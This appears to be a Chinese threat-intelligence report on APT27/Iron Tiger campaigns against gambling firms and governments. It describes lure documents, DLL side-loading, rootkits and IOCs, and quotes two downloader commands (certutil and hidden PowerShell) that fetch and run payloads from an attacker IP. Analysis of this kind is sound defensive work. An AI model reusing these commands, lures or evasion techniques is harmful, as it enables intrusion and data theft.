# [APT] APT27投递伪装政务与行业通告归档包诱导双击展示掩护PDF植入HyperBro案

* **攻击类型**：APT 定向网络间谍活动（Windows）· 客服与行业鱼叉邮件（`DOCX` 内嵌双击放大图片诱饵 / 政务行业归档诱饵）、白加黑 DLL 侧加载、驱动签名强制（DSE）绕过内核 Rootkit 隐匿及 `HyperBro` / `SysUpdate` / `CLAMBLING` 内存后门植入
* **活跃时间与地区**：2017 年 7 月起见诸早年武器化样本，2019 年 5 月–2021 年 1 月持续大规模行动（在某菲律宾博彩公司连续潜伏长达 18 个月） · 重点针对东南亚（含菲律宾）博彩与投注运营企业，以及中东与东南亚地区的政府机构、银行、电信运营商和能源行业 · 统计显示攻击者在 67 个受害者 ID 上下发了上千次远控命令（单批统计 `cmd /c` 侦察与数据窃取达数百次，大量窃取数据库、SQL 转储、源代码、Office/PDF 文档及 KeePass 密码库）
* **涉事软件与样本**：
  * **威胁行为体**：`APT27`（又名 `Iron Tiger`、`Emissary Panda`、`LuckyMouse`、`Earth Smilodon`，在 `Operation DRBControl` 中亦与 `Winnti` 共享基础设施与互斥体）
  * **恶意家族**：`HyperBro`（`thumb.dat` / `thumb.db`，`Backdoor.Win32.HYPERBRO.ENC`，SHA-256 `b823c03be8959b7636997616811ed69b2d611b8505b4f06958c7dc430e3cd681`）、`SysUpdate` 五文件演化版（又名 `Soldier`、`FOCUSFJORD`、`HyperSSL`）、`CLAMBLING`（Type 1 Backdoor，利用 Dropbox API 作次级 C2）、`RCSession`（Type 2）、`Pandora` 内核级后门（`drvx64.sys`）、`Hidden.sys` 内核 Rootkit、`PlugX RAT`（SHA-256 `9418c3ac53ed7bec0dea36918c3a1862868b2d8f4e696db509b1ec7aa09bd976`）、`Trochilus RAT`（SHA-256 `4e3e9e4613d414ba671fd35d7d70d0c3093cd322f5f297281a502420741c03c8`）、`MFC Keylogger` 与 `Cobalt Strike`
  * **滥用合法签名白程序（DLL 侧加载）**：Microsoft `MsMpEng.exe`（32 位 Antimalware Service Executable，加载恶意 `mpsvc.dll` 解密 `thumb.dat` 或 `mpsvc.mui`）、DESlock+ 数字签名程序 `dlpumgr32.exe`（加载 `DLPPREM32.DLL`）、`vlc.exe`（VLC 播放器）、中国压缩软件 `HaoZip`（被手动打补丁重定向执行流）、Chrome 安装器（加载 `goopdate.dll`）及盗用/滥用的北京金山安全软件有限公司签名证书（已吊销，签发于 2020 年 2 月，用于签署 `Hidden.sys`）
  * **漏洞与供应链入口**：`CPU-Z` 驱动漏洞 `CVE-2017-15303`（配合 `procxp152.sys` 关闭 DSE）、提权漏洞 `CVE-2017-0213`、Equation Editor `CVE-2018-0798`、SharePoint `CVE-2019-0604`、Microsoft Exchange 漏洞 `CVE-2020-0688` 及 `CVE-2021-26855/26857/26858/27065`、`Able Desktop` 聊天软件安装器供应链投毒
  * **C2 与下载基础设施**：`update[.]ipv4-cisco[.]com`、`update[.]microsoftdnsdown[.]com`、`update[.]microsoftdnsupdate[.]com`、`cdn[.]kkxx888666[.]com`、`fn[.]shopingchina[.]net`、`support[.]microsoftdnsdown[.]com`、`data[.]dropboxbeta[.]com`、`portal[.]microsoftbetastore[.]com`、`www.kkxx88866[.]com`、`www.betwln520[.]com`、`http://www.imr.co[.]kr/upload/info[.]cab`、`hxxp://juchaoba[.]com/plus/guestbook/images/setup443.exe`、`hxxp://jqb.shopingchina[.]net:88/index.php`、Dropbox API 通道及 IP `34.92.209[.]216`、`35.185.166[.]81`、`35.220.135[.]85`、`185.173.92[.]141`、`66.42.60[.]107`、`104.168.196[.]85`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：按客服语种定制的鱼叉邮件投递与归档诱饵切入

* **行为序列与强迫交互**：
  1. **客服工单语种精准投递（Operation DRBControl，2019 年 5 月）**：攻击者瞄准博彩企业对外客服支持团队（`support-<redacted>@<redacted>`），使用 `2931436431@{BLOCKED}q[.]com` 等发件人按团队语种分批投递 `.DOCX` 附件——向中文客服团队发送注册异常截图求助，向日语客服团队发送报错截图求助；另结合伪装行业/政务通告归档包及已知水坑、Exchange 漏洞等多路入口渗透。
* **真实诱骗原话 / 界面文案**：

> **【鱼叉邮件主题（Operation DRBControl 客服通道）】**
> * 中文客服团队：`"注册不了的截图"`（英文释义：`"cannot register screenshot"`）
> * 日语客服团队：`"error screenshot"`

#### 阶段 2：文档内“双击放大报错截图”与归档启动项诱导交互

* **行为序列与强迫交互**：
  1. **诱导双击 OLE 内嵌对象**：收到“用户反馈无法注册”的客服人员打开 `.DOCX` 文档后，界面中呈现一张故意模糊或缩小的提示图框，图框上方标注“注册信息错误图片”，下方明确诱导「双击放大图片」；同时在部分早期武器化文档中（2017 年 7 月）采用相同的双击图片触发脚本手法。
  2. **多态脚本/载荷激活**：受害者双击该嵌入对象后，依据文档版本不同分别触发三种加载链——直接释放内嵌恶意可执行文件（`Trojan.Win32.CLAMBLING.A`）、运行内嵌 `.bat` 批处理通过 `certutil` 拉取 `debug.exe`，或通过 PowerShell 静默下载 `test.cab` 并以 `expand` 解包执行 `config.exe`；而 RAR 归档包途径则诱导受害者解压后双击内含的引导程序（部分早期归档或传统 HyperBro 投递变体中亦同步弹出正常掩护文档以降低怀疑）。
* **真实诱骗原话 / 界面文案**：

> **【恶意 `.DOCX` 文档内部图框上下诱导文案】**
> * 图框上方：`"Registration information error picture"`（“注册信息错误图片”）
> * 图框下方：`"Double-click to enlarge picture"`（“双击放大图片”）

#### 阶段 3：合法微软/第三方签名白程序侧加载与五文件内存解密

* **行为序列与强迫交互**：
  1. **HyperBro 与 Type 1 后门白加黑侧加载**：在 `HyperBro` 部署链中，攻击者将微软签名的 32 位 `MsMpEng.exe` 与恶意 `mpsvc.dll` 及加密载荷 `thumb.dat`（传统变体中为 `thumb.db`）及含 GUID 的 `config.ini` 同目录释放；运行 `MsMpEng.exe` 时自动侧加载 `mpsvc.dll`，后者解密 `thumb.dat` 并在内存中直接展开 `HyperBro`（在 `CLAMBLING` 链中则加载 `mpsvc.mui` 并注入 `svchost.exe`，或滥用被手动打补丁的 `HaoZip` 安装程序及 Chrome 安装包加载 `goopdate.dll` + `license.rtf` 部署 `PlugX`）。
  2. **2020 年 12 月演化版 SysUpdate 五文件启动链**：Iron Tiger / APT27 将经典的“三文件”侧加载升级为“五文件”结构——合法签名 DESlock+ 可执行文件 `dlpumgr32.exe` 侧加载恶意 `DLPPREM32.DLL`，解密并加载 shellcode `DLPPREM32.bin` 在内存中释放 Launcher；无参数启动时，Launcher 自动创建 `%PROGRAMDATA%\Test\` 复制全部五文件，伪造文件时间为 `C:\Windows\system32\kernel32.dll` 的时间戳并设置隐藏+系统属性，再借 WMI 以参数 `"-up -run -x"` 重新拉起 `dlpumgr32.exe`。
  3. **配置入表与 `svchost.exe` 进程镂空**：带三参数运行后，Launcher 用硬编码 DES 密钥解密并删除 `config.res`，再加密写入注册表 `Software\Classes\scConfig` 并建立 Run 键或服务 `servTest`（显示名 `Servdisplay`）；随后解密含 32/64 位双架构代码的 `data.res`，以挂起模式启动 `C:\Windows\system32\svchost.exe -k LocalServices` 并完成进程镂空注入，恢复运行后原进程自退出。

![阶段 3 实景（报告原图）：SysUpdate 演化版五文件侧加载、WMI 启动与 svchost 进程镂空注入流程](../assets/report_screenshots/p5_apt/www-trendmicro-com-461b620594_de8a1974.png)

* **真实诱骗原话 / 界面文案**：本阶段主要为后台静默白加黑侧加载、注册表隐藏写入及 `svchost.exe` 进程注入过程，无新增前端文字诱骗文案。

#### 阶段 4：内核 Rootkit 隐匿、凭据收割与长期潜伏窃密

* **行为序列与强迫交互**：
  1. **绕过 DSE 部署内核级 Rootkit（2020 年 3 月–10 月）**：攻击者投递利用 `CPU-Z` 驱动漏洞（`CVE-2017-15303`）与 `procxp152.sys` 强行关闭 Windows 驱动签名强制（DSE），加载开源改编的 `Hidden.sys`（2020 年 10 月变体更直接使用被盗用的北京金山安全软件有限公司合法数字证书签名），在内核层面彻底隐藏 `HiddenService`、`servTest`、`TrkWkss` 注册表服务项以及 `C:\programdata\vlc\vlc.exe`、`C:\programdata\test\dlpumgr32.exe`、`C:\windows\system32\drivers\Hidden.sys` 等落盘文件；同时部署结合 `WFP` 网络过滤驱动与 `lsass.exe` 注入的 `Pandora`（`drvx64.sys`）内核后门，按 HTTP 流量中的加密令牌激活远控。
  2. **RDP 按键记录、提权与核心数据外传**：`HyperBro`（通过 `/api/v2/ajax` 连接 443 端口）、`SysUpdate`（通过 `\\.\pipe\testPipe` 管道通信）、`CLAMBLING`（等待 30 分钟后经 Dropbox API 回连并检查 `Bitcoin-Qt` 钱包 `wallet.dat`）协同工作，使用改进版 `Mimikatz`、`Quarks PwDump`、`NetPwdDump`、Chrome SQLite 密码转储工具、`EarthWorm` 隧道、Fast Reverse Proxy（FRP）及 `eventvwr.exe` / `.NET` UAC 绕过工具开展横向移动。攻击者按 `[<victim IP>]\ [<victim ID>]+[<username>]\<stolen file path>` 及含中文目录名 `"备份"`、`"UAC 提权"` 的层级归档窃取结果，批量外传数据库、SQL 转储、业务源代码、Office/PDF 文档及 KeePass 密码库。
* **真实诱骗原话 / 界面文案**：本阶段为内核隐藏驻留与后渗透数据窃取阶段，未涉及前端界面诱骗文案。

---

### 真实样本静态逆向与代码对抗特征

* **鱼叉文档内嵌脚本下载命令（Operation DRBControl）**：
  * `.bat` 内嵌对象通过 `certutil` 拉取执行二阶段载荷：
    ```bat
    cd %temp% && certutil -urlcache -split -f http://{BLOCKED}.{BLOCKED}.18.154/debug.exe &&debug.exe
    ```
  * PowerShell 内嵌对象静默下载并解包 `.cab`：
    ```bat
    cmd /c start powershell.exe -ep Bypass -NoP -NonI -W Hidden (new-object System.Net.WebClient).DownloadFile('http://{BLOCKED}.{BLOCKED}.18.154/test.cab','%TEMP%\test.cab'); expand '%temp%\test.cab' %temp% -f:* ;Start-Process '%TEMP%\config.exe'
    ```
* **HyperBro 2.0.9 逆向特征与新增 C++ 类**：
  * 编译选项关闭了栈保护 Cookie（未使用 `/GS`），硬编码版本与日期为 `2.0.9` / `"Feb 04 2015"`，C2 请求 URI 从早期 `/ajax` 升级为 `/api/v2/ajax`（443 端口），加密载体从 `thumb.db` 变为 `thumb.dat`（SHA-256 `b823c03be8959b7636997616811ed69b2d611b8505b4f06958c7dc430e3cd681`）；RTTI 暴露了新增管理类 `VTClipboardInfo`、`VTClipboardMgr`、`VTFileRename`、`VTFileRetime`、`VTKeyboardInfo`、`VTKeyboardMgr`、`VTRegeditKeyInfo`、`VTRegeditMgr`、`VTRegeditValueInfo`（移除了 `VTFileDataRes`）。
* **SysUpdate 五文件 Launcher（`CLoadInfo` 结构与参数分支）**：
  * `CLoadInfo` 关键偏移硬编码值：`+4` 复制路径 `%PROGRAMDATA%\Test\`、`+8` 白程序 `dlpumgr32.exe`、`+12` 侧加载 DLL `DLPPREM32.DLL`、`+16` shellcode `DLPPREM32.bin`、`+20` 加密载荷 `data.res`（MD5 `e43e40416520dab5b4c44ac8af907078`）、`+28` 加密配置 `config.res`、`+32` 服务键 `servTest`、`+36` 服务显示名 `Servdisplay`。
  * 依据**命令行参数个数**而非参数内容切换分支：0 参数执行复制、伪造时间戳对齐 `kernel32.dll` 并通过 WMI 以 `"-up -run -x"`（3 参数）重启；3 参数解密配置入表、设持久化并镂空注入 `svchost.exe -k LocalServices`；1 参数跳过配置与持久化直接注入。
* **内核 Rootkit（`Hidden.sys` & `Pandora`）与反取证对抗**：
  * `Pandora`（PDB 路径 `F:\Pandora\x\drv(32-64)\bin\src\drvx64.pdb`）整合开源项目 `Blackbone`、`Stryker`（利用 `CVE-2017-15303` 关闭 DSE）、`WFP Sample`、`http-parser`、`D3DES` 与 `QuickLZ`，并在 2020 年 3 月/10 月样本中分别硬编码令牌 `FHHqw@nF4Jo0vPAU180IP5h9umnd4KFi`（互斥体 `ENDnetfilter`）与 `Qp$zo&FgPBjGhm(.LGi_&j~tmhMO08)`（互斥体 `ENDdsfsfs`）；此外部分侧加载 DLL 被人为将 PE 编译时间戳篡改至未来数月（如 2020 年 3 月捕获样本的编译时间标为 `2020-08-26`）以干扰取证时间线。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Uncovering DRBControl: Inside the Cyberespionage Campaign Targeting Gambling Operations - Trend Micro](https://documents.trendmicro.com/assets/white_papers/wp-uncovering-DRBcontrol.pdf)
  * [Iron Tiger APT Updates Toolkit With Evolved SysUpdate Malware - Trend Micro](https://www.trendmicro.com/en_us/research/21/d/iron-tiger-apt-updates-toolkit-with-evolved-sysupdate-malware-va.html)
